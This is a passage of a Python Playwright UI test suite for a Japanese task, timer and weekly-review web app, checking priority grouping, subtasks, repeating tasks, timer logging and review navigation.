        old = {"2026-11-02": {"parts": {**self.WEEK_PARTS, "headline": "静かな週だった。"}, "tone": "friend", "v": "weekly-v2", "level": "short", "at": 1, "reply": {"text": "ゆっくりした", "at": 2, "edits": 0}}}
        init = "if (!localStorage.getItem('db.weekly')) localStorage.setItem('db.weekly', %s);" % json.dumps(json.dumps(old))
        page, calls = self.weekly_page({**self.PAST_WEEKS, **self.WEEK_REPORTS}, extra_init=init)
        page.wait_for_selector("#weekly-reply-open", state="visible", timeout=5_000)
        title = lambda: page.text_content("#summary-review-title")
        off = lambda: [page.is_disabled("#review-prev"), page.is_disabled("#review-next")]
        nxt = page.text_content("#summary-next-title")
        self.assertEqual([title(), off(), len(calls)], ["先週のふりかえり11/9(月)〜11/15(日)", [False, True], 1])
        for b in ("#review-prev", "#review-next"):
            box = page.locator(b).bounding_box()
            self.assertGreaterEqual(min(box["width"], box["height"]), 44)

        page.click("#review-prev")
        self.assertEqual([title(), off()], ["2週前のふりかえり11/2(月)〜11/8(日)", [False, False]])
        self.assertEqual(page.text_content("#weekly-line"), "静かな週だった。")
        self.assertEqual(page.text_content("#weekly-basis"), "日報 1 日分と記録から書いています")
        self.assertEqual(page.text_content("#weekly-reply-text"), "あなたのひとこと：ゆっくりした")
        self.assertEqual(page.locator("#view-summary a[href*=mhlw]:visible").count(), 0)  # 日報につらい言葉があった週を見返しても、相談先の案内は出さない（D-260）
        self.assertEqual(page.eval_on_selector_all("#summary-moods .summary-mood-word", "els => els.map((e) => e.textContent)"), ["—", "疲れた", "—", "—", "—", "—", "—"])
        self.assertEqual(page.eval_on_selector_all("#summary-facts dd", "els => els.map((e) => e.textContent)"), ["1日", "2件"])
        for sel in ("#weekly-reply-open", "#weekly-redo", "#weekly-consent", "#routine-review", "#weekly-none", "#weekly-status"):  # 話し方は依頼人（書いたときは友人）でも、書き直しは出さない
            self.assertTrue(page.is_hidden(sel), sel)
        self.assertEqual(page.text_content("#summary-next-title"), nxt)

        page.click("#review-prev")  # 日報も週報もない週
        self.assertEqual(title(), "3週前のふりかえり10/26(月)〜11/1(日)")
        self.assertTrue(page.is_visible("#weekly-none"))
        self.assertTrue(page.is_hidden("#weekly"))
        page.click("#review-prev")  # 日報はあるが、週報を作らなかった週。今から作らない
        self.assertEqual([title(), off()], ["4週前のふりかえり10/19(月)〜10/25(日)", [True, False]])
        self.assertTrue(page.is_visible("#weekly-none"))
        page.wait_for_timeout(300)
        self.assertEqual(len(calls), 1)
        self.assertEqual(sorted(json.loads(page.evaluate("localStorage.getItem('db.weekly')"))), ["2026-11-02", "2026-11-09"])

        page.click("#review-next")
        self.assertEqual(title(), "3週前のふりかえり10/26(月)〜11/1(日)")
        page.evaluate("location.hash = '#home'")
        page.evaluate("location.hash = '#summary'")
        self.assertEqual([title(), off()], ["先週のふりかえり11/9(月)〜11/15(日)", [False, True]])
        self.assertTrue(page.is_visible("#weekly-reply-open"))

    def test_review_arrows_only_with_past_weeks(self):
        """D-234：前の週の日報も週報もなければ ‹ › を出さない。週報の作成がオフなら、過ぎた週にも「週報はありません」を出さない"""
        page, _ = self.weekly_page(self.WEEK_REPORTS)
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertTrue(page.is_hidden("#review-nav"))
        page, calls = self.weekly_page({**self.PAST_WEEKS, **self.WEEK_REPORTS}, extra_init="localStorage.setItem('db.prefs', JSON.stringify({ voice: false, weekly: false }));")
        page.click("#review-prev")
        self.assertTrue(page.is_hidden("#weekly-none"))
        self.assertEqual(calls, [])

    def test_sync_error_shown_on_settings(self):
        """スプレッドシートへの控えが失敗したら、設定のいちばん上に出す（CR-F11）。"""
        init = "localStorage.setItem('db.sync', JSON.stringify({ url: 'https://script.google.com/macros/s/offline/exec', token: 't', lastAt: 0, lastSig: '', dirty: true, error: '通信できません' }));"
        page = self.clock_page(21, 0, "#settings", init_script=init, routes={"https://script.google.com/**": lambda r: r.abort()})
        page.wait_for_selector("#sync-alert", state="visible", timeout=3_000)
        self.assertIn("送信できていません（通信できません）", page.text_content("#sync-alert"))
        page2 = self.clock_page(21, 0, "#settings")
        self.assertTrue(page2.is_hidden("#sync-alert"))

    # ---------- 機能画面の決まり（R4。CR-F / CR-G） ----------
    def test_tabbar_stays_above_month_bands(self):
        """月の予定の帯（続く日の上に重ねて描く。D-203）が、タブバーとステータスバーの下の帯の上に重ならない（R4 の不具合と同じ形。I8-02）"""
        events = [_ev(i, f"2026-11-{i:02d}", "予定") for i in range(1, 31)]
        page = self.clock_page(20, 30, "#schedule", size=(375, 667), safe=(20, 0),
                               init_script="localStorage.setItem('schedule.view', 'month'); localStorage.setItem('db.events', %s);" % json.dumps(json.dumps(events)))
        page.wait_for_selector("#cal-grid .cal-tag", timeout=3_000)
        z = page.evaluate("""() => [getComputedStyle(document.querySelector('.tabbar')).zIndex, getComputedStyle(document.body, '::before').zIndex,
          getComputedStyle(document.querySelector('.cal-tag')).zIndex].map(Number)""")
        self.assertGreater(min(z[0], z[1]), z[2])
        # 帯がタブの位置に来るまで送っても、画面の下端にあるのはタブバー
        for y in range(0, 400, 40):
            page.evaluate("(y) => window.scrollTo({ top: y, behavior: 'instant' })", y)
            self.assertTrue(page.evaluate("document.elementFromPoint(innerWidth / 2, innerHeight - 20).closest('.tabbar') !== null"), y)

    def test_task_groups_follow_priority(self):
        """未完了のタスクは優先度ごとの見出し（▲高・●中・▼低・なし）に分かれ、中は期限の近い順（D-070、CR-G07）。"""
        tasks = [
            {"id": "1", "title": "古い", "due": "2026-11-07", "done": False, "createdAt": 1},
            {"id": "2", "title": "高・期限なし", "due": None, "priority": "high", "done": False, "createdAt": 2},
            {"id": "3", "title": "高・今日", "due": "2026-11-09", "priority": "high", "done": False, "createdAt": 3},
            {"id": "4", "title": "低", "due": None, "priority": "low", "done": False, "createdAt": 4},
            {"id": "5", "title": "変な値", "due": None, "priority": "urgent", "done": False, "createdAt": 5},
        ]
        page = self.tasks_page(tasks=tasks)
        heads = page.eval_on_selector_all("#task-list .task-group", "els => els.map(e => [e.dataset.priority, e.querySelector('.prio-tag').textContent])")
        self.assertEqual(heads, [["high", "▲高（2）▾"], ["mid", "●中▾"], ["low", "▼低（1）▾"], ["none", "なし（2）▾"]])
        self.assertEqual(self.open_titles(page), ["高・今日", "高・期限なし", "低", "古い", "変な値"])
        self.assertIn("期限切れ", page.text_content("#task-list li[data-id='1']"))  # 期限切れの表示は行に残す
        slots = page.eval_on_selector_all("#task-list .add-slot", "els => els.map(e => e.textContent)")
        self.assertEqual(slots, ["通常の作業＋"])  # 点線の欄はタスクのない優先度だけ
        pluses = page.eval_on_selector_all("#task-list .add-plus", "els => els.map(e => e.closest('.task-group').dataset.priority)")
        self.assertEqual(pluses, ["high", "low", "none"])  # タスクのある優先度は見出しの右の ＋
        self.assertEqual(page.get_attribute("#task-list .task-group[data-priority=high] .add-plus", "aria-label"), "集中が必要（優先度 高）のタスクを追加")
        # ＋ は完了の四角の上にそろう
        xs = page.evaluate("""() => ['.task-group[data-priority=high] .add-plus', 'li[data-id="3"] .task-done-btn']
          .map((q) => { const r = document.querySelector('#task-list ' + q).getBoundingClientRect(); return [Math.round(r.left), Math.round(r.right)]; })""")
        self.assertEqual(xs[0], xs[1])
        self.assertEqual(page.get_attribute("#task-list .task-group[data-priority=high] .prio-tag", "aria-label"), "優先度 高、2件。たたむ")
        # 古いデータ（優先度・ミニタスクなし）は「なし」「ミニタスクなし」として読む
        self.assertEqual(page.query_selector_all("#task-list .sub-bar"), [])

    def test_task_group_fold_is_remembered(self):
        """見出しを押すとたたみ、アプリを閉じても覚えている（D-070）。"""
        tasks = [{"id": "a", "title": "高い", "due": None, "priority": "high", "done": False, "createdAt": 1}]
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list .task-group[data-priority=high] .prio-tag")
        self.assertEqual(self.open_titles(page), [])
        self.assertEqual(page.get_attribute("#task-list .task-group[data-priority=high] .prio-tag", "aria-expanded"), "false")
        self.assertEqual(page.query_selector_all("#task-list .task-slot[data-priority=high]"), [])  # たたむと追加の欄も隠す
        self.assertIn("高（1）", page.text_content("#task-list .task-group[data-priority=high]"))  # 件数は見える
        page.reload()
        page.wait_for_selector("#view-tasks", state="visible")
        self.assertEqual(self.open_titles(page), [])
        page.click("#task-list .task-group[data-priority=high] .prio-tag")
        self.assertEqual(self.open_titles(page), ["高い"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["taskFolded"], [])

    def test_add_task_from_priority_slot(self):
        """各優先度の下の点線の欄から、その優先度のタスクを作れる。フォームはその欄に開く（D-070）。"""
        page = self.tasks_page()
        page.click("#task-list .task-slot[data-priority=mid] .add-slot")
        self.assertTrue(page.is_visible("#task-list .task-slot[data-priority=mid] #task-form"))
        self.assertEqual(page.get_attribute("#task-form .prio-chips .chip[data-priority=mid]", "aria-pressed"), "true")
        page.fill("#task-title", "見積もり")
        page.click("#task-submit")
        self.assertEqual(self.open_titles(page), ["見積もり"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["priority"], "mid")
        self.assertTrue(page.is_hidden("#task-form"))
        self.assertTrue(page.is_hidden("#task-list .task-slot[data-priority=mid] .add-slot"))  # タスクができたら点線の欄は ＋ に変わる
        # 見出しの ＋ から開くと、フォームは見出しのすぐ下（タスクより上）
        page.click("#task-list .task-group[data-priority=mid] .add-plus")
        order = page.evaluate("""() => { const f = document.getElementById('task-form').closest('li');
          return [f.previousElementSibling.dataset.priority, f.previousElementSibling.className, f.nextElementSibling.className]; }""")
        self.assertEqual(order, ["mid", "task-group", "task-item"])
        self.assertEqual(page.query_selector_all("#task-list .task-group[data-priority=mid] .add-plus"), [])  # 開いている間は ＋ を隠す
        # フォームの中で優先度を変えれば、そちらに入る
        page.fill("#task-title", "掃除")
        page.click("#task-form .prio-chips .chip[data-priority='']")
        page.click("#task-submit")
        stored = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))
        self.assertEqual([t["priority"] for t in stored], ["mid", None])
        self.assertEqual(stored[1]["subtasks"], [])
        self.assertIn("掃除", page.text_content("#task-list .task-group[data-priority=none] ~ li"))
        # やめると閉じて、欄に戻る
        page.click("#task-list .task-slot[data-priority=low] .add-slot")
        page.click("#task-cancel")
        self.assertTrue(page.is_hidden("#task-form"))
        self.assertTrue(page.is_visible("#task-list .task-slot[data-priority=low] .add-slot"))

    def test_task_row_actions_edit_and_delete(self):
        """行の丸（四角）以外を押すと操作の一覧。編集で名前・期限・優先度・日報へ・ミニタスクを直せる（D-070）。"""
        tasks = [{"id": "a", "title": "資料", "due": None, "done": False, "createdAt": 1}]
        page = self.tasks_page(tasks=tasks)
        self.assertEqual(page.query_selector_all("#task-list .task-del"), [])  # ごみ箱は行に出さない
        page.click("#task-list li[data-id=a] .task-main")
        self.assertTrue(page.is_visible("#task-actions"))
        self.assertEqual(page.text_content("#task-actions-title"), "資料")
        self.assertFalse(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["done"])  # 完了にはしない
        page.click("#task-act-edit")
        page.wait_for_selector("#task-edit", state="visible")
        page.fill("#edit-title", "資料を送る")
        page.click("#task-edit .due-chips .chip[data-due=tomorrow]")
        page.click("#task-edit .prio-chips .chip[data-priority=high]")
        page.click("#task-edit .task-more summary")  # 「完了したら日報に入れる」は「詳しく」の中（D-120）
        page.click("#edit-report")
        for name in ("下書き", "", "確認"):  # 空の名前は保存しない
            page.click("#edit-sub-add")
            page.fill("#edit-subs li:last-child input", name)
        self.assertEqual(page.text_content("#edit-sub-count"), "3/10")
        page.click("#task-edit-save")
        page.wait_for_selector("#task-edit", state="hidden")
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertEqual([t["title"], t["due"], t["priority"], t["toReport"]], ["資料を送る", "2026-11-10", "high", True])
        self.assertEqual([x["title"] for x in t["subtasks"]], ["下書き", "確認"])
        self.assertIn("資料を送る", page.text_content("#task-list .task-group[data-priority=high] ~ li"))
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-count"), "0/2")
        # 編集でミニタスクを消す。やめると何も変わらない
        page.click("#task-list li[data-id=a] .task-main")
        page.click("#task-act-edit")
        page.click("#edit-subs li:first-child .task-del")
        page.click("#task-edit-cancel")
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["subtasks"]), 2)
        page.click("#task-list li[data-id=a] .task-main")
        page.click("#task-act-edit")
        page.click("#edit-subs li:first-child .task-del")
        page.click("#task-edit-save")
        self.assertEqual([x["title"] for x in json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["subtasks"]], ["確認"])
        # 削除は赤・確認つき
        page.click("#task-list li[data-id=a] .task-main")
        self.assertIn("danger", page.get_attribute("#task-act-delete", "class"))
        page.click("#task-act-delete")
        self.assertEqual(page.text_content("#confirm-text"), "「資料を送る」を削除しますか？")
        page.click("#confirm-ok")
        page.wait_for_selector("#task-toast", state="visible", timeout=3_000)
        self.assertEqual(self.open_titles(page), [])

    def test_task_start_runs_work_timer_with_task_name(self):
        """操作の一覧の「タスクを開始」：タスクの名前で作業のタイマー（変えた時間）を始めてタイマーの画面へ（D-071）"""
        tasks = [{"id": "a", "title": "資料を作る", "due": None, "done": False, "createdAt": 1},
                 {"id": "b", "title": "済み", "due": None, "done": True, "doneAt": int(datetime(2026, 11, 9, 9, 0).timestamp() * 1000), "createdAt": 2}]
        init = "localStorage.setItem('db.timer', JSON.stringify({ custom: [], builtin: { work: 50 }, running: null, done: null }))"
        page = self.clock_page(10, 0, "#tasks", init_script="localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + init)
        page.wait_for_selector("#view-tasks", state="visible")
        page.click("#task-list li[data-id=a] .task-main")
        self.assertEqual(page.text_content("#task-act-start"), "タスクを開始作業のタイマー 50分")
        page.click("#task-act-start")
        page.wait_for_selector("#view-timer", state="visible")
        self.assertEqual(page.text_content("#timer-name"), "資料を作る")
        r = json.loads(page.evaluate("localStorage.getItem('db.timer')"))["running"]
        self.assertEqual([r["name"], r["minutes"], r["kind"]], ["資料を作る", 50, "work"])
        self.assertFalse(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["done"])  # 完了にはしない
        # 動いているタイマーがあれば確かめる。「やめる」なら置き換えない
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list li[data-id=a] .task-main")
        page.click("#task-act-start")
        self.assertEqual(page.text_content("#confirm-text"), "動いているタイマー「資料を作る」を終了して、「資料を作る」を始めますか？")
        self.assertNotIn("danger", page.get_attribute("#confirm-ok", "class"))  # 消す操作ではないので赤にしない
        page.click("#confirm-cancel")
        self.assertEqual(page.evaluate("location.hash"), "#tasks")
        # 完了したタスクには出さない
        page.click("#done-section summary")
        page.click("#done-list li[data-id=b] .task-main")
        self.assertTrue(page.is_hidden("#task-act-start"))

    def test_timer_picks_from_todays_tasks(self):
        """今日のタスクから選ぶ（D-217）：見込み時間を入れた、今日の未完了のタスクだけ。入口は1行（件数つき）で、なければ出さない。押すと見込み時間で始まる"""
        t = lambda i, title, **k: {"id": i, "title": title, "due": "2026-11-09", "done": False, "createdAt": 1, "estimate": 30, **k}
        tasks = [t("low", "掃除", estimate=15, priority="low"), t("none", "見込みなし", estimate=None), t("other", "明日の分", due="2026-11-10"), t("done", "済み", done=True, doneAt=1794182400000),
                 t("high", "とても長い名前のタスク「来期の採用計画と売上の報告をまとめて部長に送る」", estimate=240, priority="high"), t("plan", "今日やる分", due="2026-11-20", plan="2026-11-09")]
        page = self.clock_page(10, 0, "#timer", day=9, size=(375, 667), init_script="if (!localStorage.getItem('db.tasks')) localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)))
        entry = page.locator("#timer-tasks-open")
        self.assertEqual(entry.text_content(), "今日のタスクから選ぶ3件›")
        self.assertGreaterEqual(entry.bounding_box()["height"], 44)
        self.assertEqual(len(self.timer_rows(page)), 4)  # 登録したタイマーには混ぜない
        page.evaluate("Sound.history.length = 0")
        entry.click()
        rows = page.eval_on_selector_all("#timer-tasks-list li", "els => els.map((e) => [e.dataset.id, e.querySelector('.timer-min').textContent, e.querySelectorAll('button').length])")
        self.assertEqual(rows, [["high", "240分", 1], ["low", "15分", 1], ["plan", "30分", 1]])  # 優先度の高い順。直すのはタスクの画面で
        self.assertTrue(all(h >= 44 for h in page.eval_on_selector_all("#timer-tasks button", "els => els.map((e) => e.getBoundingClientRect().height)")))
        self.assertEqual(page.evaluate("(() => { const d = document.getElementById('timer-tasks'); return [d.scrollWidth - d.clientWidth, document.documentElement.scrollWidth - innerWidth]; })()"), [0, 0])
        page.click("#timer-tasks-close")
        self.assertTrue(page.is_hidden("#timer-tasks"))
        self.assertEqual(page.evaluate("Sound.history"), ["open", "close"])
        entry.click()
        page.click("#timer-tasks-list li[data-id=plan] button")
        self.assertTrue(page.is_hidden("#timer-tasks"))
        run = self.timer_state(page)["running"]
        self.assertEqual([run["name"], run["minutes"], run["taskId"], page.text_content("#timer-name")], ["今日やる分", 30, "plan", "今日やる分"])
        # タスクの画面から始めても、同じ長さ。見込みがなければ「作業」の時間
        self.quit_timer(page)
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list li[data-id=high] .task-main")
        self.assertEqual(page.text_content("#task-act-start"), "タスクを開始見込み時間のタイマー 4時間")
        page.click("#task-act-start")
        self.assertEqual(self.timer_state(page)["running"]["minutes"], 240)
        self.quit_timer(page)
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list li[data-id=none] .task-main")
        self.assertEqual(page.text_content("#task-act-start"), "タスクを開始作業のタイマー 25分")
        page.click("#task-actions-close")
        # 全部終わったら、入口の行も消える
        page.evaluate("() => { const l = JSON.parse(localStorage['db.tasks']); l.forEach((x) => { x.done = true; x.doneAt = Date.now(); }); localStorage['db.tasks'] = JSON.stringify(l); location.hash = '#timer'; }")
        page.wait_for_selector("#timer-tasks-open", state="hidden", timeout=3_000)

    def test_timer_log_actual_time_for_task(self):
        """タイマーの記録（D-117）：タスクから始めたタイマーだけ、終わったとき・途中で止めたときに実際の分を残す（決めた時間まで）。
        操作の一覧とミニタスクに「見込み ・ 実際」、週次サマリーに見込みとの差"""
        tasks = [{"id": "a", "title": "資料", "due": None, "estimate": 60, "done": False, "createdAt": 1,
                  "subtasks": [{"id": "s", "title": "下書き", "done": False}]}]
        init = "localStorage.setItem('db.timer', JSON.stringify({ custom: [], builtin: { work: 25 }, running: null, done: null }))"
        page = self.clock_page(10, 0, "#tasks", init_script="localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + init)
        log = lambda: json.loads(page.evaluate("localStorage.getItem('db.timerLog') || '[]'"))
        page.click("#task-list li[data-id=a] .task-main")
        self.assertEqual(page.text_content("#task-actions-time"), "見込み 1時間")
        page.click("#task-act-start")
        page.wait_for_selector("#view-timer", state="visible")
        self.assertRegex(page.text_content("#timer-rest"), r"^(60:00|59:5\d|1:00:00)$")  # 見込み時間の長さ（D-217）
        page.clock.run_for(60 * 60_000 + 2_000)  # 最後まで
        page.wait_for_function("JSON.parse(localStorage.getItem('db.timerLog') || '[]').length === 1", timeout=5_000)
        self.assertEqual([(x["taskId"], x["minutes"], x["how"]) for x in log()], [("a", 60, "done")])
        # もう一度始めて、10分で止める
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list li[data-id=a] .task-main")
        page.click("#task-act-start")
        page.wait_for_selector("#view-timer", state="visible")
        page.clock.run_for(4 * 60_000)
        page.click("#timer-pause")  # 一時停止の間は数えない（D-206）
        page.clock.run_for(30 * 60_000)
        page.click("#timer-pause")
        page.clock.run_for(6 * 60_000)
        self.quit_timer(page)
        self.assertEqual([(x["minutes"], x["how"]) for x in log()], [(60, "done"), (10, "stopped")])
        # タスクからではないタイマーは数えない
        self.one_off_timer(page, 5)
        page.clock.run_for(3 * 60_000)
        self.quit_timer(page)
        self.assertEqual(len(log()), 2)
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list li[data-id=a] .task-main")
        self.assertEqual(page.text_content("#task-actions-time"), "見込み 1時間 ・ 実際 1時間10分（タイマー2回）")
        page.click("#task-actions-close")
        page.click("#task-list li[data-id=a] .sub-bar")
        self.assertEqual(page.text_content("#task-list .sub-meta"), "見込み 1時間 ・ 実際 1時間10分（タイマー2回）")
        # 完了すると、週次サマリーに見込みとの差（70 / 60 → 2割多い）
        page.click("#task-list li[data-id=a] .task-done-btn")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.tasks'))[0].done === true", timeout=3_000)
        page.evaluate("location.hash = '#summary'")
        page.evaluate("Summary.render(new Date(Date.now() + 7 * 864e5))")  # ふりかえりは先週の分（D-150）。次の週に見る
        facts = page.eval_on_selector_all("#summary-facts dt, #summary-facts dd", "els => els.map(e => e.textContent)")
        self.assertIn("見込みと実際", facts)
        self.assertEqual(facts[facts.index("見込みと実際") + 1], "見込みより2割多い（1件）")
        self.assertEqual(page.evaluate("Tasks.estimateText(90)"), "1時間30分")

    def test_task_repeat_by_weekdays(self):
        """くり返し（D-123）：曜日をいくつでも選べる。選んだ曜日になると今日のやる日に出る。終わっていなければ前の分を今日に移す（2件にしない）。
        終わっていれば同じ中身で新しい1件。消すとくり返しもやめる"""
        page = self.tasks_page(day=10)  # 2026-11-10（火）
        tasks = lambda p: json.loads(p.evaluate("localStorage.getItem('db.tasks')"))
        page.click(ADD_NONE)
        page.fill("#task-title", "洗濯")
        self.assertEqual(page.text_content("#task-repeat-label"), "くり返し")  # 曜日はフォームにそのまま（D-125）
        for d in ("1", "3", "5"):  # 月・水・金
            page.click(f"#task-form .repeat-chips [data-day='{d}']")
        # やる日は曜日で決まる。帯は消さずに押せなくし、「くり返しで選んだ曜日になります」と出す（D-132）
        self.assertTrue(page.is_visible("#task-form .plan-chips"))
        self.assertIn("is-off", page.get_attribute("#task-form .plan-chips", "class"))
        self.assertTrue(page.is_disabled("#task-form .plan-chips [data-plan=today]"))
        self.assertEqual(page.text_content("#task-form .plan-by-repeat"), "くり返しで選んだ曜日になります")
        self.assertTrue(page.is_visible("#task-form .plan-by-repeat"))
        page.click("#task-submit")
        t = tasks(page)[0]
        self.assertEqual([t["repeat"], t["plan"], t["routineId"]], [[1, 3, 5], "2026-11-11", t["id"]])  # 次の水曜
        self.assertEqual(page.text_content("#task-list .task-due"), "明日やる ・ 毎週 月・水・金")
        # 水曜：今日のやる日。終わらせずに金曜 → 前の分が金曜に移る（2件にしない）
        init = lambda lst: "localStorage.setItem('db.tasks', %s)" % json.dumps(json.dumps(lst))
        page = self.tasks_page(day=13, tasks=tasks(page))  # 金曜
        self.assertEqual([(x["plan"], x["done"]) for x in tasks(page)], [("2026-11-13", False)])
        # 金曜に終わらせる → 土曜は何もしない → 月曜に新しい1件
        page.click("#task-list .task-done-btn")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.tasks'))[0].done === true", timeout=3_000)
        page = self.tasks_page(day=14, tasks=tasks(page))
        self.assertEqual(len(tasks(page)), 1)
        page = self.tasks_page(day=16, tasks=tasks(page))  # 月曜
        lst = tasks(page)
        self.assertEqual(len(lst), 2)
        new = [x for x in lst if not x["done"]][0]
        self.assertEqual([new["title"], new["plan"], new["repeat"], new["routineId"]], ["洗濯", "2026-11-16", [1, 3, 5], lst[0]["routineId"]])
        # 1週間たっても、くり返しのいちばん新しい1件は残る（終わっていても）
        page.click("#task-list .task-done-btn")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.tasks')).every((x) => x.done)", timeout=3_000)
        page = self.tasks_page(day=26, tasks=tasks(page))  # 10日後の木曜：終わったものは残り（D-216）、木曜なので作らない
        self.assertEqual([(x["plan"], x["done"]) for x in tasks(page)], [("2026-11-13", True), ("2026-11-16", True)])
        page = self.tasks_page(day=27, tasks=tasks(page))  # 金曜：新しい1件だけ作る
        self.assertEqual(sorted((x["plan"], x["done"]) for x in tasks(page)), [("2026-11-13", True), ("2026-11-16", True), ("2026-11-27", False)])
        # 90日を過ぎたら、くり返しのいちばん新しい1件だけ残る（次を作るもとになるため）
        far = [{**x, "doneAt": x["doneAt"] - 90 * 86_400_000} for x in tasks(page) if x["done"]]
        page = self.tasks_page(day=26, tasks=far)
        self.assertEqual([x["plan"] for x in tasks(page)], ["2026-11-16"])
        page = self.tasks_page(day=27, tasks=[{"id": "n", "title": "洗濯", "due": None, "plan": "2026-11-27", "done": False, "createdAt": 9, "repeat": [1, 3, 5], "routineId": "n"}])
        # 終わらせたあと、新しい回が来る前に消す → くり返しもやめる（残った完了済みからも作らない）
        lst = tasks(page) + [{"id": "old", "title": "洗濯", "due": None, "done": True, "doneAt": int(datetime(2026, 11, 26, 9, 0).timestamp() * 1000),
                              "createdAt": 0, "repeat": [1, 3, 5], "routineId": tasks(page)[0]["routineId"]}]
        page = self.tasks_page(day=27, tasks=lst)
        page.click("#task-list .task-main")
        page.click("#task-act-delete")
        page.click("#confirm-ok")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.tasks')).length === 1", timeout=3_000)
        self.assertEqual(tasks(page)[0]["repeat"], [])
        page = self.tasks_page(day=30, tasks=tasks(page))  # 月曜でも作らない
        self.assertEqual(len(tasks(page)), 1)
        # 編集でくり返しを足す
        page.evaluate("location.hash = '#tasks'")
        page = self.tasks_page(day=10, tasks=[{"id": "b", "title": "ゴミ出し", "due": None, "done": False, "createdAt": 1}])
        page.click("#task-list .task-main")
        page.click("#task-act-edit")
        page.click("#task-edit .repeat-chips [data-day='2']")  # 火曜（今日）
        page.click("#task-edit-save")
        t = tasks(page)[0]
        self.assertEqual([t["repeat"], t["plan"], t["routineId"]], [[2], "2026-11-10", "b"])

    def test_subtasks_open_check_add_and_limit(self):
        """ミニタスク：行の下に「済み/全部」の帯と ▾。開くと親の下に並び、最後に「＋ ミニタスクを追加」。10個まで（D-070）。"""
        subs = [{"id": f"s{i}", "title": f"小{i}", "done": i < 2, "doneAt": None} for i in range(5)]
        tasks = [{"id": "a", "title": "親", "due": None, "done": False, "createdAt": 1, "subtasks": subs}]
        page = self.tasks_page(tasks=tasks)
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-count"), "2/5")
        self.assertEqual(page.get_attribute("#task-list li[data-id=a] .sub-bar", "aria-expanded"), "false")
        self.assertEqual(page.query_selector_all("#task-list .sub-row"), [])  # ふだんはたたむ
        page.click("#task-list li[data-id=a] .sub-bar")
        titles = lambda: page.eval_on_selector_all("#task-list .sub-title", "els => els.map(e => e.textContent)")
        # 済みの子は「✓ 済み◯件」にたたむ。押すと見える（D-134）
        self.assertEqual(titles(), ["小2", "小3", "小4"])
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-done-btn"), "✓ 済み2件")
        page.click("#task-list li[data-id=a] .sub-done-btn")
        self.assertEqual(titles(), ["小2", "小3", "小4", "小0", "小1"])
        page.click("#task-list li[data-id=a] .sub-done-btn")
        self.assertEqual(titles(), ["小2", "小3", "小4"])
        say = page.text_content("#tasks-say-line")
        page.click("#task-list .sub-row[data-sub=s2] .sub-check")
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-count"), "3/5")
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-done-btn"), "✓ 済み3件")
        self.assertEqual(page.text_content("#tasks-say-line"), say)  # キィニチは何も言わない
        self.assertTrue(page.is_hidden("#task-toast"))
        stored = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertTrue(stored["subtasks"][2]["done"])
        self.assertFalse(stored["done"])  # 全部終わっても親は自動で完了にしない
        page.click("#task-list li[data-id=a] .sub-add-btn")
        page.press("#task-list li[data-id=a] .sub-add-form input", "Enter")  # 空のままなら閉じる
        self.assertTrue(page.is_visible("#task-list li[data-id=a] .sub-add-btn"))
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["subtasks"]), 5)
        for sid in ("s3", "s4"):
            page.click(f"#task-list .sub-row[data-sub={sid}] .sub-check")
        self.assertFalse(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["done"])
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-count"), "5/5")
        # 足す：1つずつ。10個まで
        page.click("#task-list li[data-id=a] .sub-add-btn")
        self.assertTrue(page.evaluate("document.activeElement.matches('.sub-add-form input')"))
        for i in range(5):  # 足したあとも欄は開いたまま
            page.fill("#task-list li[data-id=a] .sub-add-form input", f"足す{i}")
            page.press("#task-list li[data-id=a] .sub-add-form input", "Enter")
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-count"), "5/10")
        self.assertEqual(page.query_selector_all("#task-list li[data-id=a] .sub-add"), [])  # 10個で欄ごと消える
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["subtasks"]), 10)
        # 子の見た目（D-134）：一段弱い文字、完了の四角は 18px、「＋ 追加」は小さな文字、子の一覧は暗い面と金の縦線
        css = lambda sel, prop: page.eval_on_selector(sel, f"e => getComputedStyle(e).{prop}")
        self.assertEqual(css("#task-list .sub-title", "color"), css("#task-list .sub-bar", "color"))  # どちらも --color-text-secondary
        self.assertNotEqual(css("#task-list .sub-title", "color"), css("#task-list .task-title", "color"))
        self.assertEqual(page.eval_on_selector("#task-list .sub-row .task-check", "e => e.getBoundingClientRect().width"), 18)
        self.assertIn("2px 0px 0px", css("#task-list .sub-list", "boxShadow"))
        self.assertNotEqual(css("#task-list .sub-list", "backgroundColor"), "rgba(0, 0, 0, 0)")
        # 進み具合の帯は短く、親の名前のすぐ下（帯の上端が行の下端より上）
        self.assertEqual(page.eval_on_selector("#task-list .sub-track", "e => e.getBoundingClientRect().width"), 64)
